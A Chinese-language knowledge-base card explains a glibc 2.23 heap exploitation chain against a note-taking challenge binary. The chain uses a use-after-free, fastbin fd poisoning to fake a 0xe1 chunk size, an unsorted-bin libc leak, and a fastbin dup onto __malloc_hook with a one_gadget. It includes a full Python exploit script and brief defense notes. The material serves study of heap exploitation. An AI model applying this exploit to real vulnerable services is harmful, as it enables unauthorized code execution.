---
id: binary-pwn-heap-glibc223-uaf-fastbin-size-extend-unsorted-leak-malloc-hook
title: glibc 2.23 仅能申请 0x70/0x30 的 UAF 堆题：fd 投毒到块中改相邻 size 为 0xe1 进 unsorted bin 泄 libc，fastbin dup 打 __malloc_hook 直跳 one_gadget
type: scenario
domain: binary
path: binary/pwn/heap
technique: heap-uaf-fastbin-size-extend-unsorted-leak-malloc-hook
tags:
- heap
- glibc-2.23
- uaf
- fastbin
- unsorted-bin
- malloc-hook
- one-gadget
- chunk-extend
- pwn
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1300
  verified_at: '2026-12-15T11:12:01+08:00'
  notes: 已对照原文及12张图核对：addnote/shownote/freenote 源码（01-03，freenote free 后不置空）、exp 全部步骤（UAF 泄堆 fd 投毒改 0xe1 进 unsorted、fastbin dup free9/10/9 打 malloc_hook-0x23 写 one_gadget 0xf0274、delete(3) 二次触发 malloc_printerr）与原文一致；littlenote 3 个 binary 名未入卡；原文未明写 glibc 版本，2.23 系按 libc 偏移 0x3c4b78/0xf0274 推断（卡片与正文已注明），affected_versions 留空正确；dedup top 候选 uaf-fastbin-dup-malloc-hook-realloc-onegadget 为不同链（0x98 大块直进 unsorted+realloc+6 栈帧），差异成立；无 sources、无 CTF/比赛名、domain=binary 与 path 第一段一致。
url: /docs/binary/pwn/heap/binary-pwn-heap-glibc223-uaf-fastbin-size-extend-unsorted-leak-malloc-hook/
draft: false
kb_aliases:
- UAF 改 chunk size 进 unsorted bin
- 只有 fastbin 尺寸的 UAF 利用
- 0xe1 chunk extend UAF
- fastbin dup malloc_hook one_gadget
- double free 触发 malloc_printerr 调 malloc_hook
- malloc_hook-0x23 one_gadget
---

## 一句话结论

当 glibc 2.23 堆题只允许 0x60/0x20（chunk 0x70/0x30）两种 fastbin 尺寸且 delete 存在 UAF 时：先用 UAF 读 fastbin `fd` 泄堆地址；再把 `fd` 投毒到堆块中间，让下一次分配返回可控地址以改写相邻 chunk 的 size（0x7f 校验 + 0xe1），free 后得到 0xe0 大块进 unsorted bin，再经 UAF `show` 读 `fd` 泄 libc；最后 fastbin dup（free 9/10/9）把分配引到 `__malloc_hook-0x23` 写入 one_gadget，并用 double free 触发的 `malloc_printerr` 错误路径再次调用 `malloc` 而进入 `__malloc_hook` 拿 shell。

## 原理

- **程序形态**：`addnote()` 先 `malloc(0x60)`（chunk 0x70）存 note，随后问 "Want to keep your note?"：答 `N` 则 `free(note)` 再 `malloc(0x20)`（chunk 0x30）备份仍写同一索引；`freenote()` 只 `free(note[v1])` 不置空；`shownote()` 直接 `puts(note[v1])` 打印——free 后还能读、还能再 free，UAF 读写齐备。
- **UAF 泄堆**：`delete(1); delete(2); show(2)`，fastbin 的 `fd`（指向 chunk 1 的地址）被 `puts` 打出 → heap 基址。
- **UAF 投毒改 size**：再 `delete(1)`（此时 fastbin 链表头是 chunk 2，不触发 fastbin double-free 的 head 比较）后，`add(p64(heap1+0x40))` 把已释放 chunk 的 `fd` 改成堆块中部地址；连续 `add` 让某次 malloc 返回 `heap1+0x40` 这类块中位置，写入 `p64(0x7f)`/`p64(0xe1)` 把相邻 chunk 的 size 改成 0xe1；`delete(6)` 时 `_int_free` 按假 size 把 0xe0 范围整块放进 unsorted bin（覆盖原 0x70 chunk 与邻块）。
- **泄 libc**：unsorted bin 块的 `fd/bk` 指向 `main_arena+0x58`；`show(2)` 读出泄露值（exp 用 `leak-0x3c4b78` 得 libc 基址，`malloc_hook = leak-0x68`，`one_gadget = base+0xf0274`，偏移按 libc 版本校准）。
- **fastbin dup 打 hook**：`free(9); free(10); free(9)` 顺序让 9 出现在 fastbin 链两次（double-free 检查只比对链表头）；`add(p64(malloc_hook-0x23))` 覆盖 fd，之后 `add` 两次命中 fake chunk（`malloc_hook-0x23` 处 size 字段为 0x7f，fastbin index 校验通过；`0x7f` 也可先经块中写预置），再 `add('e'*0x13+p64(one))` 把 one_gadget 写到 `__malloc_hook`。
- **触发**：`delete(3); delete(3)` 造成 double free → glibc 2.23 `malloc_printerr("double free or corruption (fasttop)")` 的错误处理路径会再走 `malloc` → 进入 `__malloc_hook` → one_gadget（0xf0274）执行 `execve("/bin/sh", ...)`；本 libc 下该 one_gadget 在 malloc_printerr 路径的栈环境下约束直接满足，无需再借 realloc+6 调栈。
- 成立前提：glibc 2.23（无 tcache、保留 `__malloc_hook`，偏移 0x3c4b78/0xf0274 对应），且程序只有 fastbin 尺寸无法直接 free 出 unsorted 块。

## 触发条件

- glibc 2.23 一类无 tcache、保留 `__malloc_hook` 的 libc（exp 偏移：unsorted 泄露 0x3c4b78、one_gadget 0xf0274）。
- delete 后指针不置空（UAF 可 show、可再 free）；add 可向已释放块写入任意内容（fastbin fd 可控）。
- 申请尺寸仅 0x60/0x20（chunk 0x70/0x30），没有可直接申请/释放进 unsorted bin 的大块。
- 有 show 接口能打印已释放 chunk 的内容。

## 利用步骤

1. `add` 若干 0x70 chunk（0–4）；`delete(1); delete(2); show(2)` 读 fastbin fd → heap 地址。
2. `delete(1)` 后再 `add(p64(heap1+0x40))` 投毒 fd；连续 `add` 让分配落在块中部，写入 `p64(0x7f)` 与 `p64(0xe1)` 改相邻 chunk size。
3. `delete(6)` 使 0xe0 块进 unsorted bin；`show(2)` 读 fd/bk → libc 基址、`malloc_hook`、one_gadget。
4. fastbin dup：`free(9); free(10); free(9)`；`add(p64(malloc_hook-0x23))`、`add('c'*0x60)`、`add('d'*0x38+p64(0x7f))`、`add('e'*0x13+p64(one_gadget))` 写 `__malloc_hook`。
5. `delete(3); delete(3)` 触发 double free 错误路径的 `malloc` → `__malloc_hook` → one_gadget → shell。

## PoC

原文 exp 核心（pwn 交互封装略）：

```python
# 1) UAF 泄堆：fastbin fd
add('0'*8); add('1'*8); add('2'*8); add('3'*0x20); add('4'*0x20)
delete(1); delete(2)
show(2)
heap1 = u64(r.recvline()[:-1].ljust(8,'\x00'))

# 2) UAF 投毒 + 改相邻 size 0xe1 -> unsorted bin 泄 libc
delete(1)
add(p64(heap1+0x40))
add('6'*0x60)
add('7'*0x38+p64(0x7f))
add('z'*0x20+p64(0)+p64(0xe1))
delete(6)
show(2)
leakl = u64(r.recvline()[:-1].ljust(8,'\x00'))
lbase = leakl - 0x7ffff7dd1b78 + 0x7ffff7a0d000   # main_arena+0x58 = 0x3c4b78
one   = lbase + 0xf0274
mhk   = leakl - 0x68

# 3) fastbin dup -> __malloc_hook = one_gadget
add('9'*0x20); add('a'*0x20)
delete(9); delete(10); delete(9)
add(p64(mhk-0x23))
add('c'*0x60)
add('d'*0x38+p64(0x7f))
add('e'*0x13+p64(one))

# 4) 触发：double free -> malloc_printerr -> malloc -> __malloc_hook
delete(3); delete(3)
r.interactive()
```

说明：`add` 在程序里 `malloc(0x60)` 读 0x60 内容后再答 `Y/N`（`N` 会 free 原块并改 malloc(0x20)，即 0x30 备份块 UAF 的来源）；上述为原文脚本关键步骤，未在本机复跑。

## 变体与关联

- 同套「0x71→0xe1 → unsorted leak → fastbin attack __malloc_hook」的溢出版：[[binary-pwn-heap-chunk-extend-size-overlap-unsorted-leak-fastbin-malloc-hook]]（那边用 edit 堆溢出改 size，无 UAF；本卡用 UAF fd 投毒在块中写 size，多了 UAF 泄堆与 double free 触发路径）。
- 同 glibc 2.23 UAF + fastbin dup + malloc_hook 的另一形态：[[binary-pwn-heap-glibc223-uaf-fastbin-dup-malloc-hook-realloc-onegadget]]（0x98 大块直接进 unsorted + realloc+6 调栈帧 one_gadget 0x4527a；本卡无大块可用，靠改 size 造 leak，one_gadget 0xf0274 直跳）。
- 改 top 指针的另一路：[[binary-pwn-heap-glibc223-top-relocate-freehook-system]]。
- 边界：开 tcache（2.26+）后需改 tcache poisoning；2.34+ 移除 hooks；libc 偏移不同需按附件重算。

## 检测与防御

- 程序侧：free 后置空指针并校验索引已分配状态（防 UAF）；edit/read 严格按分配大小限长；对 chunk size 与 malloc 记录做一致性校验。
- 缓解：开启 tcache（2.26+）、safe-linking（2.32+）、升级到移除 `__malloc_hook` 的 glibc（2.34+）。
- 调试线索：fastbin 链上出现堆中部地址（fd 被投毒）、unsorted bin 块覆盖仍被引用的 chunk、`malloc_printerr("double free or corruption (fasttop)")` 后被转去执行 one_gadget。
